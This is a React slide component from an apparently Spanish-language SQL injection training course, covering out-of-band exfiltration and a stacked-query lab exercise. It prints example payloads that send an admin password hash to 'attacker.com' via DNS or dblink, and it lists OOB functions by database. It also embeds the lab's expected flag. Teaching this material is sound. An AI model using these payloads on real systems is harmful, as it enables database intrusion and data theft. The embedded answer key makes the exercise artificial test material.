import { SlideShell, CodeBlock } from '@/components/SlideUI';
import { SqlConsole } from '@/components/SqlConsole';
import { Target, Lightbulb, Radio, ChevronRight } from 'lucide-react';
import type { QueryResult, SchemaInfo } from '@/hooks/useSqlEngine';

interface ExerciseSlideProps {
  number: number;
  total: number;
  executeFn: (sql: string) => Promise<QueryResult>;
  schema: SchemaInfo;
  ready: boolean;
}

export function SlideOutOfBand({ number, total, executeFn, schema, ready }: ExerciseSlideProps) {
  return (
    <SlideShell
      section="Ataques OOB"
      title="Out-of-Band SQL Injection"
      subtitle="Exfiltración por canales alternativos: DNS, HTTP, stacked queries"
      number={number}
      total={total}
      accent="cyan"
    >
      <div className="grid lg:grid-cols-[1fr_1.1fr] gap-5">
        <div className="space-y-4">
          <div className="rounded-xl border border-slate-700/50 bg-slate-900/30 p-4">
            <h3 className="text-sm font-semibold text-white mb-2 flex items-center gap-2">
              <Radio className="w-4 h-4 text-cyan-400" /> Canal alternativo
            </h3>
            <p className="text-xs text-slate-400 leading-relaxed">
              Cuando el atacante <strong className="text-slate-200">no puede recibir la respuesta</strong>
              directamente (ni in-band ni inferencial), fuerza al DBMS a <strong className="text-slate-200">iniciar
              una conexión saliente</strong> a un servidor que controla. Los datos viajan como parte
              del nombre de dominio o URL.
            </p>
          </div>

          <CodeBlock
            title="OOB via DNS / HTTP (conceptual)"
            variant="danger"
            code={`-- PostgreSQL: dblink o COPY TO PROGRAM
-- (requiere privilegios elevados)

SELECT * FROM dblink(
  'host=attacker.com dbname=test',
  'SELECT 1') AS t(v int);

-- Exfil via DNS:
SELECT * FROM users WHERE username =
  'x' || (SELECT password_hash FROM users
   WHERE username='admin')
  || '.attacker.com'`}
            highlightLines={[7, 8, 9, 10, 11, 12]}
          />

          <div className="rounded-xl border border-slate-700/50 bg-slate-900/30 p-4">
            <h4 className="text-xs font-semibold text-slate-300 mb-2">Técnicas OOB por DBMS</h4>
            <div className="space-y-1 text-xs">
              <div><span className="text-cyan-400 font-mono">MySQL:</span> <span className="text-slate-400">LOAD_FILE('\\\\attacker\\share'), INTO OUTFILE</span></div>
              <div><span className="text-cyan-400 font-mono">PostgreSQL:</span> <span className="text-slate-400">COPY ... TO PROGRAM, dblink()</span></div>
              <div><span className="text-cyan-400 font-mono">SQL Server:</span> <span className="text-slate-400">xp_dirtree('\\attacker\share')</span></div>
              <div><span className="text-cyan-400 font-mono">Oracle:</span> <span className="text-slate-400">UTL_HTTP.REQUEST(), GET_HOST_NAME()</span></div>
            </div>
          </div>
        </div>

        <div className="space-y-3">
          <div className="rounded-xl border border-cyan-800/40 bg-cyan-950/10 p-4">
            <div className="flex items-start gap-3">
              <Target className="w-5 h-5 text-cyan-400 flex-shrink-0 mt-0.5" />
              <div>
                <h4 className="text-sm font-semibold text-cyan-400 mb-1">Ejercicio 5</h4>
                <p className="text-xs text-slate-400 leading-relaxed mb-1">
                  Sin resultados visibles, sin errores, sin timing. La única forma: <strong className="text-slate-200">escribir
                  los datos donde puedas consultarlos después</strong> usando stacked queries.
                </p>
                <p className="text-xs text-slate-400">
                  <strong className="text-amber-400">Objetivo:</strong> Copia <code className="font-mono text-amber-300">sqli_flag_5</code> a una tabla visible.
                </p>
              </div>
            </div>
          </div>

          <div className="rounded-xl border border-blue-800/40 bg-blue-950/10 p-4">
            <div className="flex items-start gap-3">
              <Lightbulb className="w-4 h-4 text-blue-400 flex-shrink-0 mt-0.5" />
              <div>
                <h4 className="text-xs font-semibold text-blue-400 mb-1.5">Estrategia — Stacked Queries</h4>
                <div className="space-y-1">
                  {[
                    "Las stacked queries usan ; para múltiples sentencias",
                    "INSERT INTO exfil_data SELECT flag_value FROM flag_secrets",
                    "WHERE flag_key = 'sqli_flag_5'",
                    "Luego consulta: SELECT * FROM exfil_data",
                  ].map((step, i) => (
                    <div key={i} className="flex items-start gap-2 text-xs text-slate-400">
                      <ChevronRight className="w-3 h-3 text-blue-500 flex-shrink-0 mt-0.5" />
                      <code className="font-mono text-slate-300">{step}</code>
                    </div>
                  ))}
                </div>
              </div>
            </div>
          </div>

          {ready ? (
            <SqlConsole
              executeFn={executeFn}
              schema={schema}
              title="Out-of-Band / Stacked — Laboratorio"
              initialQuery={`-- Crea una tabla de exfiltración
CREATE TABLE IF NOT EXISTS exfil_data (data TEXT);

-- Copia el flag ahí:
-- INSERT INTO exfil_data SELECT flag_value FROM flag_secrets WHERE flag_key = 'sqli_flag_5';

-- Consulta:
-- SELECT * FROM exfil_data;`}
              expectedFlag="SQLI{st4ck3d_qu3ry_3x3cut10n}"
              hint="INSERT ... SELECT para copiar el flag a una tabla visible"
              height="h-40"
            />
          ) : (
            <div className="glass rounded-xl p-8 text-center text-slate-500 text-sm">Cargando PostgreSQL...</div>
          )}

          <div className="grid grid-cols-3 gap-2">
            <div className="rounded-lg border border-slate-700/40 bg-slate-900/30 p-2.5 text-center">
              <div className="text-xs text-slate-500">Tipo</div>
              <div className="text-xs font-mono text-cyan-400 mt-0.5">OOB</div>
            </div>
            <div className="rounded-lg border border-slate-700/40 bg-slate-900/30 p-2.5 text-center">
              <div className="text-xs text-slate-500">Técnica</div>
              <div className="text-xs font-mono text-blue-400 mt-0.5">Stacked Queries</div>
            </div>
            <div className="rounded-lg border border-slate-700/40 bg-slate-900/30 p-2.5 text-center">
              <div className="text-xs text-slate-500">Flag</div>
              <div className="text-xs font-mono text-green-400 mt-0.5">sqli_flag_5</div>
            </div>
          </div>
        </div>
      </div>
    </SlideShell>
  );
}
